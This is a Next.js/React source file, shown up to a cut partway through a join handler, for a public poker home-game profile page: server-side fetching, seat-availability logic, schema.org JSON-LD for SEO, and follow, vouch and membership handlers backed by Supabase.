/**
 * ══════════════════════════════════════════════════════════════════════════
 *  UNIFIED PUBLIC HOME GAME PAGE — SSR edition (Phase 2)
 *  /hub/home-games/[slug]
 * ══════════════════════════════════════════════════════════════════════════
 *
 *  Phase 2 upgrade over the Phase 1 client-fetched version:
 *    - getServerSideProps loads data server-side so crawlers + first paint
 *      both get the full group profile, cover image, upcoming games.
 *    - JSON-LD structured data: LocalBusiness for the host + Event for each
 *      upcoming game. Real SEO signal for each group.
 *    - og:image resolves to the group's cover (or avatar) so shares on
 *      social media carry a proper card.
 *    - 404 is a real HTTP 404 (not a client-rendered "Not found" page)
 *      so search engines drop dead links correctly.
 */

import React, { useEffect, useState, useRef } from 'react';
import { createPortal } from 'react-dom';
import { useRouter } from 'next/router';
import Link from 'next/link';
import Head from 'next/head';
import { resolveAvatarDisplay, handleAvatarImageError } from '../../../src/lib/resolveAvatarDisplay';
import SEOHead from '../../../src/components/seo/SEOHead';
import dynamic from 'next/dynamic';
const HouseRulesSummary = dynamic(
  () => import('../../../src/components/home-games/HouseRulesPanel').then((m) => m.HouseRulesSummary),
  { ssr: false },
);
const PlayerPhase3Panel = dynamic(
  () => import('../../../src/components/home-games/PlayerPhase3Panel'),
  { ssr: false },
);
import { homeGameJoinOutcome } from '../../../src/lib/home-games/joinOutcome.mjs';
import { readAttributionSource } from '../../../src/lib/home-games/powerPack.mjs';
import FaqSection from '../../../src/components/seo/FaqSection';
import HomeGameSeoFooterKit from '../../../src/components/home-games/HomeGameSeoFooterKit';
import { homeGameDescription } from '../../../src/lib/home-games/homeGameSeo.mjs';
import {
  DEFAULT_EVENT_IMAGE,
  deriveEventEndDate,
  deriveOfferValidFrom,
} from '../../../src/lib/seo/eventSchemaHelpers.mjs';
import UniversalHeader from '../../../src/components/ui/UniversalHeader';
import PokerNearMeFamilyNav from '../../../src/components/poker-near-me/PokerNearMeFamilyNav';
import PnmImageHeader from '../../../src/components/poker-near-me/PnmImageHeader';
import DeepRouteSignalDeck from '../../../src/components/poker-near-me/DeepRouteSignalDeck';
import PokerNearMeRecentRail from '../../../src/components/poker-near-me/PokerNearMeRecentRail';
import HamburgerMenu from '../../../src/components/ui/HamburgerMenu';
import useTrainingBus from '../../../src/hooks/useTrainingBus';
import { supabase } from '../../../src/lib/supabase';
import { getAccessToken, getSafeUser } from '../../../src/lib/authUtils';
import PokerNearMeConsole from '../../../src/components/poker-near-me/PokerNearMeConsole';
import VerifiedHostBadge from '../../../src/components/home-games/VerifiedHostBadge';
import useHomeLocale from '../../../src/components/home-games/useHomeLocale';
import HomeGameLineup from '../../../src/components/home-games/HomeGameLineup';
import HomeCommunity from '../../../src/components/home-games/HomeCommunity';
import TournamentList from '../../../src/components/home-games/TournamentList';
import AgeConfirmation from '../../../src/components/home-games/AgeConfirmation';
import ReportHomeGame from '../../../src/components/home-games/ReportHomeGame';
import PaymentSafetyNotice from '../../../src/components/home-games/PaymentSafetyNotice';
import HostReliabilityChip from '../../../src/components/home-games/HostReliabilityChip';
import { ensurePlayerAge } from '../../../src/lib/home-games/terms.mjs';
import { isNoAnswer } from '../../../src/lib/home-games/keepLastRead.mjs';
import { trustErrorCode, trustErrorMessage } from '../../../src/lib/home-games/trustMessages.mjs';
import { pausedMessage } from '../../../src/lib/home-games/featureSwitches.mjs';
import PokerCardText from '../../../src/components/social/PokerCardText';
import { safeCopyToClipboard } from '../../../src/lib/clipboard';
import { toast } from '../../../src/stores/toastStore';
import { rememberPokerPlace, capturePokerNearMeEvent } from '../../../src/lib/poker-near-me/activity';

import { firstThatFits } from '../../../src/lib/seo/titleFit';
import { safeImageUrl } from '../../../src/lib/security/imageHosts.js';
import { stateCodeToSlug, cityTitleToSlug } from '../../../src/lib/home-games/locationUtils';
const GAME_TYPE_LABELS = {
  nlh: "No-Limit Hold'em",
  nlhe: "No-Limit Hold'em",
  plo: 'Pot-Limit Omaha',
  plo4: 'PLO',
  plo5: '5-Card PLO',
  plo8: 'PLO Hi-Lo',
  mixed: 'Mixed Games',
  limit: "Limit Hold'em",
  short_deck: 'Short Deck',
};

const FREQUENCY_LABELS = {
  weekly: 'Weekly',
  biweekly: 'Every 2 Weeks',
  monthly: 'Monthly',
  irregular: 'Irregular',
  daily: 'Daily',
};

const SITE_URL = 'https://smarter.poker';

// ── Server-side data fetch ─────────────────────────────────────────────────
// Check current publication on every request, including public-to-private changes.
export async function getServerSideProps({ params, res, req }) {
  res.setHeader('Cache-Control', 'private, no-store');
  const slug = params?.slug;
  if (!slug || typeof slug !== 'string') {
    return { notFound: true };
  }

  // Resolve absolute API URL from the request headers for same-host fetch.
  const rawHost = req.headers['x-forwarded-host'] || req.headers.host || '';
  const host = String(rawHost).split(',')[0].trim();
  const rawProto = req.headers['x-forwarded-proto'] || 'https';
  const proto = String(rawProto).split(',')[0].trim();
  const base = host ? `${proto}://${host}` : SITE_URL;

  // Forward the visitor's originating IP to the API.
  //
  // The handler calls applyRateLimit(req, res, LIMITS.read), and
  // src/lib/apiRateLimit.js keys its bucket on x-real-ip, then the rightmost
  // x-forwarded-for value, then socket.remoteAddress. This SSR fetch carries
  // none of the visitor's headers, so without this every SSR render for every
  // visitor collapsed into a single shared bucket per lambda instance — one
  // crawler burst tripped it and real users started getting error pages.
  // Passing the client IP through gives each visitor their own bucket again.
  const clientIp = String(req.headers['x-real-ip'] || '').split(',')[0].trim();
  const fwdFor = String(req.headers['x-forwarded-for'] || '').trim();
  const ssrHeaders = { 'User-Agent': 'sp-ssr' };
  if (clientIp) ssrHeaders['x-real-ip'] = clientIp;
  if (fwdFor) ssrHeaders['x-forwarded-for'] = fwdFor;
  else if (clientIp) ssrHeaders['x-forwarded-for'] = clientIp;

  try {
    const apiRes = await fetch(`${base}/api/public/home-games/${encodeURIComponent(slug)}`, {
      headers: ssrHeaders,
    });

    if (apiRes.status === 404) {
      return { notFound: true };
    }
    if (!apiRes.ok) {
      // Upstream is throttled or broken — 503 + Retry-After, not 500. A 500
      // tells a crawler the URL itself is broken and it gets dropped from the
      // index; a 503 is the "come back shortly" signal this actually is.
      res.statusCode = 503;
      res.setHeader('Retry-After', '60');
      return { props: { data: null, serverError: true } };
    }

    const json = await apiRes.json();
    if (!json?.success || !json?.data) {
      return { notFound: true };
    }

    // No stale HTML after a host unlists or makes their group private.

    return { props: { data: json.data, serverError: false } };
  } catch (err) {
    console.warn('[App] Handled exception:', err?.message || err);
    res.statusCode = 503;
    res.setHeader('Retry-After', '60');
    return { props: { data: null, serverError: true } };
  }
}

function formatStakesLine(group) {
  const type = GAME_TYPE_LABELS[group.default_game_type] || group.default_game_type?.toUpperCase() || 'Poker';
  const stakes = group.default_stakes ? ` ${group.default_stakes}` : '';
  return `${type}${stakes}`;
}

function formatSchedule(group) {
  const freq = FREQUENCY_LABELS[group.frequency] || group.frequency;
  if (!freq) return null;
  if (group.typical_day) return `${freq} · ${group.typical_day}`;
  return freq;
}

function formatDate(dateStr) {
  if (!dateStr) return '';
  // Parsed and shown in UTC. Without the Z this was the viewer's own midnight,
  // so in London every summer game showed the day before.
  const d = new Date(String(dateStr).slice(0, 10) + 'T00:00:00Z');
  return d.toLocaleDateString('en-US', { weekday: 'short', month: 'short', day: 'numeric', timeZone: 'UTC' });
}

function formatTime(t) {
  if (!t) return '';
  // This field is already wall time at the game. A viewer's daylight
  // saving transition must never move the room's 2 AM game to 3 AM.
  const match = /^([01]?\d|2[0-3]):([0-5]\d)(?::[0-5]\d(?:\.\d+)?)?$/.exec(String(t));
  if (!match) return 'Time Unconfirmed';
  const h = Number(match[1]);
  return `${h % 12 || 12}:${match[2]} ${h < 12 ? 'AM' : 'PM'}`;
}

// One interpretation for the visible card, incoming links, the final
// submission check and crawler offers. A party can occupy several seats.
function seatRequestsClosed(game, now = Date.now()) {
  return !game || game.rsvp_closed === true || game.rsvps_closed === true
    || (game.status != null && !['scheduled', 'confirmed'].includes(game.status))
    || (!!game.rsvp_closes_at && !(Date.parse(game.rsvp_closes_at) > now));
}

function availableSeats(g) {
  if (seatRequestsClosed(g)) return 0;
  const occupied = g.rsvp_seats ?? g.rsvp_yes ?? 0;
  if (!Number.isSafeInteger(g.max_players) || g.max_players < 1 ||
      !Number.isSafeInteger(occupied) || occupied < 0 ||
      (g.rsvp_seats == null && g.rsvp_yes == null)) return null;
  return Math.max(0,g.max_players-occupied);
}

function seatReceipt(json,eventId) {
  const outcome = json?.data;
  const response = outcome?.rsvp?.response;
  const membership = outcome?.membership?.status;
  if (json?.success !== true || !eventId || outcome?.event?.id !== eventId ||
      !['yes','waitlist'].includes(response) ||
      !['approved','pending','active','host','owner'].includes(membership)) return null;
  return { response, membership, confirmed: response === 'yes' && outcome.rsvp.is_confirmed === true &&
    membership !== 'pending' && outcome.wait_for_host_approval === false };
}

// A previously opened profile may now be unlisted, renamed or have a
// different owner. Share only the currently advertised room and event.
async function readPublicRoom(page, group, hostId) {
  if (!group?.id || group.is_private || !page?.slug) return false;
  try {
    const response = await fetch('/api/public/home-games/' + encodeURIComponent(page.slug) + '?preview=1',
      {credentials:'omit', cache:'no-store'});
    if (!response.ok) return false;
    const body = await response.json();
    const live = body?.data;
    if (body?.success !== true || live?.group?.id !== group.id || live.group.is_private ||
        live.group.is_active === false || live.group.visibility === 'private' || live.page?.slug !== page.slug ||
        live.page?.name !== page.name || live.page?.is_public === false || live.page?.home_listing?.paused ||
        !Array.isArray(live.upcoming_games)) return false;
    if ((hostId && live.host?.id !== hostId) || (page.id && live.page.id !== page.id)) return false;
    return live;
  } catch {
    return false;
  }
}

async function verifiedShare(page, group, eventId, hostId) {
  const live=await readPublicRoom(page,group,hostId);
  return !!live && (!eventId || live.upcoming_games.some(game=>game?.id === eventId && !seatRequestsClosed(game)));
}

// An RSVP applies to the date, cost and guest policy the player reviewed.
// A changed attendance count alone is harmless. The server assigns any waitlist.
function sameSeatOffer(chosen, live) {
  if (!chosen?.id || chosen.id !== live?.id || seatRequestsClosed(live)) return false;
  return ['scheduled_date','start_time','timezone','title','game_type','format','stakes',
    'buyin_min','buyin_max','allow_guests','guest_limit','max_players'].every(key=>chosen[key]===live[key]);
}


function buildHomeGameFaqs(data) {
  if (!data?.page || !data?.group) return [];
  const { page, group } = data;
  const name = String(page.name || 'This Home Game').trim();
  const location = [page.city, page.state].filter(Boolean).join(', ');
  const stakes = formatStakesLine(group);
  const frequency = FREQUENCY_LABELS[group.frequency] || group.frequency || 'Scheduled';
  return [
    {
      question: `What Poker Games And Stakes Are Played At ${name}?`,
      answer: `${name} Hosts ${stakes || 'Home Poker Games'} On A ${frequency} Schedule${location ? ` In ${location}` : ''}. Confirm Current Blind Levels, Seat Availability, And House Rules Directly With The Host On Smarter.Poker.`,
    },
    {
      question: `How Do I Request A Seat At ${name}?`,
      answer: `Sign In To Your Free Smarter.Poker Account And Use The Request Seat Or Follow Controls On This Page. Hosts Review Seat Requests Directly And Share Confirmed Table Details With Approved Players.`,
    },
  ];
}

// Build JSON-LD for crawlers. One LocalBusiness for the host, one Event per
// upcoming game, plus BreadcrumbList, SpeakableSpecification, and FAQPage.
function buildJsonLd(data) {
  if (data?.group?.is_private) return [];
  const { page, group, host, upcoming_games = [] } = data;
  const canonicalUrl = `${SITE_URL}/hub/home-games/${page.slug}`;
  const stateCode = page.state ? String(page.state).trim().toLowerCase() : '';
  const faqs = buildHomeGameFaqs(data);

  const localBusiness = {
    '@context': 'https://schema.org',
    '@type': 'LocalBusiness',
    '@id': canonicalUrl,
    name: page.name,
    description: group.description || page.description || '',
    url: canonicalUrl,
    image: page.cover_url || page.avatar_url || undefined,
    address: (page.city || page.state)
      ? {
        '@type': 'PostalAddress',
        addressLocality: page.city || undefined,
        addressRegion: page.state || undefined,
        addressCountry: page.country || 'US',
      }
      : undefined,
    // NO aggregateRating. There is no review system for home groups —
    // member_count is a membership count, not a rating count, and the old
    // hardcoded ratingValue '5' published a fabricated 5-star review card for
    // every group on the platform. Google treats unsubstantiated review markup
    // as spam and issues sitewide manual actions for it. member_count is
    // factually a join count, so it is emitted as interactionStatistic
    // instead; restore aggregateRating only when real ratings exist.
    interactionStatistic: group.member_count
      ? {
        '@type': 'InteractionCounter',
        interactionType: 'https://schema.org/JoinAction',
        userInteractionCount: group.member_count,
      }
      : undefined,
  };

  const events = upcoming_games
    .filter((g) => g.scheduled_date)
    .map((g) => {
      const remaining = availableSeats(g);
      const startIso = g.start_time
        ? `${g.scheduled_date}T${String(g.start_time).slice(0, 8)}`
        : g.scheduled_date;
      const eventOrganizer = host && host.display_name
        ? { '@type': 'Person', name: host.display_name }
        : { '@type': 'Organization', name: page.name, url: canonicalUrl };
      return {
        '@context': 'https://schema.org',
        '@type': 'Event',
        name: g.title || `${GAME_TYPE_LABELS[g.game_type] || g.game_type || 'Poker'} ${g.stakes || ''}`.trim(),
        description: g.description || `${page.name} - ${formatStakesLine(group)}`,
        image: page.cover_url || page.avatar_url || DEFAULT_EVENT_IMAGE,
        url: canonicalUrl,
        startDate: startIso,
        endDate: deriveEventEndDate(startIso),
        eventAttendanceMode: 'https://schema.org/OfflineEventAttendanceMode',
        eventStatus: 'https://schema.org/EventScheduled',
        location: {
          '@type': 'Place',
          name: page.name,
          address: {
            '@type': 'PostalAddress',
            addressLocality: page.city || undefined,
            addressRegion: page.state || undefined,
            addressCountry: 'US',
          },
        },
        organizer: eventOrganizer,
        performer: {
          '@type': 'Organization',
          name: page.name,
          url: canonicalUrl,
        },
        offers: g.buyin_min != null
          ? {
            '@type': 'Offer',
            price: g.buyin_min,
            priceCurrency: 'USD',
            availability: seatRequestsClosed(g) ? 'https://schema.org/OutOfStock'
              : remaining === 0 ? 'https://schema.org/SoldOut'
              : remaining === null ? 'https://schema.org/LimitedAvailability'
              : 'https://schema.org/InStock',
            validFrom: deriveOfferValidFrom(startIso),
            url: canonicalUrl,
          }
          : undefined,
        // Dan-fix/tournament-jsonld: tournaments get extra schema fields
        // that improve Google Rich Results eligibility for events with a
        // hard registration cap. maximumAttendeeCapacity is a recognized
        // schema.org property; remainingAttendeeCapacity is a Google
        // extension for events with a partial fill.
        maximumAttendeeCapacity: g.format === 'tournament' && g.max_players
          ? g.max_players
          : undefined,
        remainingAttendeeCapacity: g.format === 'tournament' && remaining !== null
          ? remaining
          : undefined,
        // Tournaments also benefit from a more specific name pattern that
        // search engines can parse for "[buy-in] [structure] tournament"
        // intent. Falls back to the simple title for cash games.
        about: g.format === 'tournament'
          ? `Live Poker Tournament${g.structure ? ` (${g.structure})` : ''}${g.buyin_min != null ? ` - $${g.buyin_min} buy-in` : ''}`
          : undefined,
      };
    });

  const breadcrumbItems = [
    { name: 'Smarter.Poker', item: `${SITE_URL}/` },
    { name: 'Home Games', item: `${SITE_URL}/hub/home-games/near-me` },
    ...(stateCode
      ? [{ name: String(page.state).toUpperCase(), item: `${SITE_URL}/hub/home-games/in/${encodeURIComponent(stateCode)}` }]
      : []),
    { name: page.name, item: canonicalUrl },
  ];

  const breadcrumbList = {
    '@context': 'https://schema.org',
    '@type': 'BreadcrumbList',
    '@id': `${canonicalUrl}#breadcrumb`,
    itemListElement: breadcrumbItems.map((item, idx) => ({
      '@type': 'ListItem',
      position: idx + 1,
      name: item.name,
      item: item.item,
    })),
  };

  const webPage = {
    '@context': 'https://schema.org',
    '@type': 'WebPage',
    '@id': `${canonicalUrl}#webpage`,
    url: canonicalUrl,
    name: page.name,
    inLanguage: 'en-US',
    isPartOf: { '@id': `${SITE_URL}/#website` },
    speakable: {
      '@type': 'SpeakableSpecification',
      cssSelector: ['h1', '.hgs-tagline', '.faq-section'],
    },
  };

  const faqPage = faqs.length > 0
    ? {
      '@context': 'https://schema.org',
      '@type': 'FAQPage',
      '@id': `${canonicalUrl}#faq`,
      mainEntity: faqs.map((item) => ({
        '@type': 'Question',
        name: item.question,
        acceptedAnswer: { '@type': 'Answer', text: item.answer },
      })),
    }
    : null;

  return [localBusiness, webPage, breadcrumbList, ...(faqPage ? [faqPage] : []), ...events];
}

// ── Component ──────────────────────────────────────────────────────────────
export default function PublicHomeGamePage({ data: initial, serverError }) {
  // A restored browser page may still contain a room the host has paused.
  // Scope every recheck to the original payload so a late result cannot
  // overwrite another room after client-side navigation.
  const [refreshed,setRefreshed]=useState(null);
  const data=refreshed && refreshed.initial===initial ? refreshed.room : initial;
  useEffect(()=>{
    if (!initial?.group?.id || initial.group.is_private || serverError) return;
    let version=0;
    const refresh=async()=>{
      if (document.hidden) { version++; return; }
      const request=++version;
      const room=await readPublicRoom(initial.page,initial.group,initial.host?.id);
      if (version===request) setRefreshed({initial,room:room || null});
    };
    const restored=e=>{if(e.persisted) void refresh();};
    document.addEventListener('visibilitychange',refresh);
    window.addEventListener('pageshow',restored);
    window.addEventListener('online',refresh);
    return ()=>{
      version++;
      document.removeEventListener('visibilitychange',refresh);
      window.removeEventListener('pageshow',restored);
      window.removeEventListener('online',refresh);
    };
  },[initial,serverError]);
  // The Pages router reuses the page between slugs. Recreate all modals,
  // draft guest names, role gates and follow/vouch state on identity changes.
  const [identity, setIdentity] = useState(undefined);
  useEffect(() => {
    let active = true;
    let observed = false;
    const subscription = supabase.auth?.onAuthStateChange?.((_event,session) => {
      if (!active) return;
      observed = true;
      setIdentity(session?.user?.id || null);
    })?.data?.subscription;
    void (async () => {
      try {
        const user = await getSafeUser(supabase);
        if (active && !observed) setIdentity(user?.id || null);
      } catch {
        if (active && !observed) setIdentity(null);
      }
    })();
    return () => { active = false; subscription?.unsubscribe(); };
  }, []);
  return <RoomProfile key={JSON.stringify([data?.page?.slug,data?.group?.id,!!data?.group?.is_private,identity])}
    data={data} serverError={serverError} currentUserId={identity} />;
}

function RoomProfile({ data, serverError, currentUserId }) {
  const router = useRouter();
  useTrainingBus('hub-home-games-slug');
  const [menuOpen, setMenuOpen] = useState(false);
  const [copyState, setCopyState] = useState('');
  const [shareModalOpen, setShareModalOpen] = useState(false);
  const shareLock = useRef(false);
  const [sharing, setSharing] = useState(false);
  const [sharePosted, setSharePosted] = useState(false);
  const initialFollowerCount = data?.page?.follower_count || 0;
  const [isFollowing, setIsFollowing] = useState(false);
  // A Home Game follow waits for the host's approval in Commander (F6b).
  const [followPending, setFollowPending] = useState(false);
  const [followerCount, setFollowerCount] = useState(initialFollowerCount);
  const [followBusy, setFollowBusy] = useState(false);
  const [followError, setFollowError] = useState('');
  // Add Friend state
  const [friendState, setFriendState] = useState('none'); // 'none' | 'pending' | 'friends'
  const [friendBusy, setFriendBusy] = useState(false);

  // Join Group State
  const { tr } = useHomeLocale();
  const [joinBusy, setJoinBusy] = useState(false);
  // Player age confirmation recorded through hg_accept_terms before a join request.
  const [ageConfirmed, setAgeConfirmed] = useState(false);
  const [memberStatus, setMemberStatus] = useState(null); // null (loading) | 'none' | DB statuses: 'pending' | 'approved' | 'declined' | 'banned' ('active' is legacy client-side only)

  // Vouch state
  const [hasVouched, setHasVouched] = useState(false);
  const [vouchCount, setVouchCount] = useState(0);
  const [vouchBusy, setVouchBusy] = useState(false);
  const [vouchers, setVouchers] = useState([]);
  const [vouchersModalOpen, setVouchersModalOpen] = useState(false);
  // Host Reputation (from quality_score + vitality_score)
  const [qualityScore, setQualityScore] = useState(0);
  const [vitalityScore, setVitalityScore] = useState(0);

  // Seat-picker modal state (phase 41 — replaces old yes/maybe/no request-seat flow)
  const [seatEvent, setSeatEvent] = useState(null);        // event object when picker is open
  const [membershipError, setMembershipError] = useState(false);
  const [isCoHost, setIsCoHost] = useState(false); // An approved admin of this group

  // Non-member seat request. The live seat grid is member-gated, so visitors
  // arriving from search (the entire audience of this page) get the
  // request-a-seat flow instead of an error box with no way forward.
  const [seatRequestBusy, setSeatRequestBusy] = useState(false);
  const [seatRequestNote, setSeatRequestNote] = useState('');
  const [seatRequestGuestCount, setSeatRequestGuestCount] = useState(0);
  const [seatRequestGuestNames, setSeatRequestGuestNames] = useState('');
  const [seatRequestResult, setSeatRequestResult] = useState(null); // { response, membership }

  // Synchronous locks to prevent rapid-fire race conditions
  const followLockRef = useRef(false);
  const vouchLockRef = useRef(false);
  const joinLockRef = useRef(false);
  const friendLockRef = useRef(false);
  const messageLockRef = useRef(false);
  const [messageBusy,setMessageBusy] = useState(false);
  const seatRequestLockRef = useRef(false);
  const seatRequestGeneration = useRef(0);
  const trackedHomeGameRef = useRef(null);
  const mounted = useRef(false);
  useEffect(() => {
    mounted.current = true;
    return () => { mounted.current = false; };
  }, []);

  useEffect(() => {
    const trackedPage = data?.page;
    if (currentUserId === undefined || data?.group?.is_private || !trackedPage?.slug || trackedHomeGameRef.current === trackedPage.slug) return;
    trackedHomeGameRef.current = trackedPage.slug;
    const href = `/hub/home-games/${encodeURIComponent(trackedPage.slug)}`;
    rememberPokerPlace({
      href,
      title: trackedPage.name,
      subtitle: [trackedPage.city, trackedPage.state].filter(Boolean).join(', ') || 'Home Game Community',
      kind: 'home_game',
    });
    capturePokerNearMeEvent('deep_route_viewed', {
      route_family: 'home_game',
      state: trackedPage.state,
      city: trackedPage.city,
    });
  }, [data,currentUserId]);

  // Fetch member status for the Join Group button
  // NOTE: group?.id comes from data?.group?.id — safe because this
  // useEffect only runs when currentUserId is set, which happens after
  // mount, long after the data prop is validated by the serverError guard.
  const groupIdForMemberCheck = data?.group?.id;
  const membershipRevision=useRef(0);
  useEffect(() => {
    if (!currentUserId || !groupIdForMemberCheck) return;
    const revision=membershipRevision.current;
    let cancelled = false;
    (async () => {
      try {
        // BUG-FIX: was 'commander_home_group_members' (doesn't exist).
        // Correct table is 'commander_home_members'.
        const { data: memberRow, error } = await supabase
          .from('commander_home_members')
          .select('status, role')
          .eq('group_id', groupIdForMemberCheck)
          .eq('user_id', currentUserId)
          .maybeSingle();
        if (!cancelled && revision===membershipRevision.current) {
          if (error) { setMembershipError(true); return; }
          setMemberStatus(memberRow?.status || 'none');
          setIsCoHost(memberRow?.status === 'approved' && memberRow.role === 'admin');
        }
      } catch { if (!cancelled && revision===membershipRevision.current) setMembershipError(true); }
    })();
    return () => { cancelled = true; };
  }, [currentUserId, groupIdForMemberCheck]);

  // On mount (and whenever slug changes), check if the current authed user
  // is already following this home game. Silent failure for anonymous users —
  // the Follow button just shows the "follow" state and gates auth on click.
  const slugForFollow = data?.page?.slug;
  const groupIsPrivate = Boolean(data?.group?.is_private);
  const sourceRef=useRef(null);
  const viewRecorded=useRef(false);
  function sourceLabel() {
    if (!sourceRef.current) sourceRef.current=readAttributionSource(window.location.search,document.referrer);
    return sourceRef.current;
  }
  function seatDestination(eventId) {
    const base='/hub/home-games/'+encodedSlug+'?seatEvent='+encodeURIComponent(eventId);
    const source=sourceLabel();
    return source==='direct' ? base : base+'&src='+encodeURIComponent(source);
  }
  function recordOutcome(stage,gameId) {
    if (!mounted.current || !currentUserId || !groupIdForMemberCheck || groupIsPrivate) return;
    // Send the known source label only, never a referrer, URL, note or guest list.
    void (async()=>{
      try {
        await supabase.rpc('hg_record_attribution',{p_group:groupIdForMemberCheck,
          p_source:sourceLabel(),p_stage:stage,...(gameId?{p_game:gameId}:{})});
      } catch { /* Telemetry must never change the acknowledged operation. */ }
    })();
  }
  const [mutualRegulars, setMutualRegulars] = useState(0);
  const encodedSlug = slugForFollow ? encodeURIComponent(slugForFollow) : '';
  useEffect(() => {
    if (!currentUserId || !groupIdForMemberCheck || groupIsPrivate) return undefined;
    let active = true;
    if (!viewRecorded.current) { viewRecorded.current=true; recordOutcome('view'); }
    supabase.rpc('hg_mutual_regulars', { p_group: groupIdForMemberCheck }).then(({ data: resData, error }) => {
      if (active && !error && resData?.ok && Number.isInteger(resData.mutual_count)) setMutualRegulars(resData.mutual_count);
    }, () => {});
    return () => { active = false; };
  }, [currentUserId, groupIdForMemberCheck, groupIsPrivate]);
  useEffect(() => {
    if (currentUserId === undefined || !encodedSlug) return;
    let cancelled = false;
    (async () => {
      try {
        const token = await getAccessToken();
        if (!token) return;
        const resp = await fetch(`/api/public/home-games/${encodedSlug}/follow`, {
          headers: { Authorization: `Bearer ${token}` },
        });
        if (!resp.ok) return;
        const json = await resp.json();
        if (cancelled) return;
        if (typeof json.is_following === 'boolean') setIsFollowing(json.is_following);
        setFollowPending(json.pending === true);
        if (typeof json.follower_count === 'number') setFollowerCount(json.follower_count);
      } catch {
        /* non-fatal */
      }
    })();
    return () => { cancelled = true; };
  }, [encodedSlug,currentUserId]);

  // Fetch vouch state + voucher list on mount
  useEffect(() => {
    if (currentUserId === undefined || !encodedSlug) return;
    let cancelled = false;
    (async () => {
      try {
        const token = await getAccessToken();
        const headers = token ? { Authorization: `Bearer ${token}` } : {};
        const resp = await fetch(`/api/public/home-games/${encodedSlug}/vouch`, { headers });
        if (!resp.ok) return;
        const json = await resp.json();
        if (cancelled) return;
        if (typeof json.vouch_count === 'number') setVouchCount(json.vouch_count);
        if (typeof json.has_vouched === 'boolean') setHasVouched(json.has_vouched);
        if (Array.isArray(json.vouchers)) setVouchers(json.vouchers);
        if (typeof json.quality_score === 'number') setQualityScore(json.quality_score);
        if (typeof json.vitality_score === 'number') setVitalityScore(json.vitality_score);
      } catch { /* non-fatal */ }
    })();
    return () => { cancelled = true; };
  }, [encodedSlug,currentUserId]);

  const handleFollowToggle = async () => {
    if (followBusy || followLockRef.current) return;
    followLockRef.current = true;
    setFollowBusy(true);
    setFollowError('');

    // EAGER STATE SYNCHRONIZATION: Update UI immediately (BFCache-safe)
    // Tapping while Following or Requested withdraws; otherwise it asks to
    // follow, which the host approves before the count moves.
    const wasFollowing = isFollowing;
    const wasPending = followPending;
    const wasActive = wasFollowing || wasPending;
    setIsFollowing(false);
    setFollowPending(!wasActive);
    if (wasFollowing) setFollowerCount(prev => Math.max(0, prev - 1));

    try {
      const token = await getAccessToken();
      if (!token) {
        // Not signed in — rollback optimistic state and bounce to login
        setIsFollowing(wasFollowing);
        setFollowPending(wasPending);
        if (wasFollowing) setFollowerCount(prev => prev + 1);
        const returnTo = typeof window !== 'undefined' ? window.location.pathname : `/hub/home-games/${encodedSlug}`;
        router.push(`/auth/login?redirect=${encodeURIComponent(returnTo)}`);
        return;
      }
      const method = wasActive ? 'DELETE' : 'POST';
      const resp = await fetch(`/api/public/home-games/${encodedSlug}/follow`, {
        method,
        headers: { Authorization: `Bearer ${token}` },
      });
      const json = await resp.json().catch(() => ({}));
      if (!resp.ok || !json.success) {
        throw Object.assign(new Error(typeof json.error === 'string' ? json.error : 'Follow Action Failed'), { status: resp.ok ? 502 : resp.status });
      }
      // The server's answer is authoritative for the state and the count.
      if (typeof json.is_following === 'boolean') setIsFollowing(json.is_following);
      setFollowPending(json.pending === true);
      if (typeof json.follower_count === 'number') setFollowerCount(json.follower_count);
    } catch (err) {
      console.warn('[App] Handled exception:', err?.message || err);
      toast.error(isNoAnswer(err) ? 'Failed To Update Follow Status. Resyncing State...' : err.message);
      // Authoritative state resynchronization
      try {
        const token = await getAccessToken();
        if (token) {
          const resp = await fetch(`/api/public/home-games/${encodedSlug}/follow`, {
            headers: { Authorization: `Bearer ${token}` },
          });
          if (resp.ok) {
            const json = await resp.json();
            if (typeof json.is_following === 'boolean') setIsFollowing(json.is_following);
            setFollowPending(json.pending === true);
            if (typeof json.follower_count === 'number') setFollowerCount(json.follower_count);
          }
        }
      } catch (resyncError) {
        console.warn('Follow-state resync failed:', resyncError);
        toast.error('Follow Status Could Not Be Confirmed. Refresh This Page Before Retrying.');
      }
    } finally {
      setFollowBusy(false);
      followLockRef.current = false;
    }
  };

  const handleVouchToggle = async () => {
    if (vouchBusy || vouchLockRef.current) return;
    vouchLockRef.current = true;
    // Gate: must be signed in
    const token = await getAccessToken();
    if (!token) {
      const returnTo = typeof window !== 'undefined' ? window.location.pathname : `/hub/home-games/${encodedSlug}`;
      vouchLockRef.current = false;
      router.push(`/auth/login?redirect=${encodeURIComponent(returnTo)}`);
      return;
    }
    setVouchBusy(true);
    const wasVouched = hasVouched;
    // Optimistic update
    setHasVouched(!wasVouched);
    setVouchCount(prev => wasVouched ? Math.max(0, prev - 1) : prev + 1);
    try {
      const method = wasVouched ? 'DELETE' : 'POST';
      const resp = await fetch(`/api/public/home-games/${encodedSlug}/vouch`, {
        method,
        headers: { Authorization: `Bearer ${token}` },
      });
      const json = await resp.json().catch(() => ({}));
      if (!resp.ok || !json.success) {
        throw Object.assign(new Error(typeof json.error === 'string' ? json.error : 'Vouch Action Failed'), { status: resp.ok ? 502 : resp.status });
      }
      if (typeof json.vouch_count === 'number') setVouchCount(json.vouch_count);
      // Refresh vouchers list for the modal
      const listResp = await fetch(`/api/public/home-games/${encodedSlug}/vouch`, { headers: { Authorization: `Bearer ${token}` } });
      if (listResp.ok) {
        const listJson = await listResp.json();
        if (Array.isArray(listJson.vouchers)) setVouchers(listJson.vouchers);
      }
    } catch (err) {
      console.warn('Vouch error:', err);
      // A refusal has a reason the player can act on; only silence is the network.
      toast.error(isNoAnswer(err) ? 'Network Error. Resyncing State...' : err.message);
      try {
        const listResp = await fetch(`/api/public/home-games/${encodedSlug}/vouch`, { headers: { Authorization: `Bearer ${token}` } });
        if (listResp.ok) {
          const listJson = await listResp.json();
          if (typeof listJson.has_vouched === 'boolean') setHasVouched(listJson.has_vouched);
          if (typeof listJson.vouch_count === 'number') setVouchCount(listJson.vouch_count);
          if (Array.isArray(listJson.vouchers)) setVouchers(listJson.vouchers);
        }
      } catch (resyncError) {
        console.warn('Vouch-state resync failed:', resyncError);
        toast.error('Vouch Status Could Not Be Confirmed. Refresh This Page Before Retrying.');
      }
    } finally {
      setVouchBusy(false);
      vouchLockRef.current = false;
    }
  };

  // handleJoinGroup: uses data?.group via optional chain — safe before and after serverError guard.
  const handleJoinGroup = async () => {
    if (joinBusy || joinLockRef.current) return;
    joinLockRef.current = true;

    if (!currentUserId) {
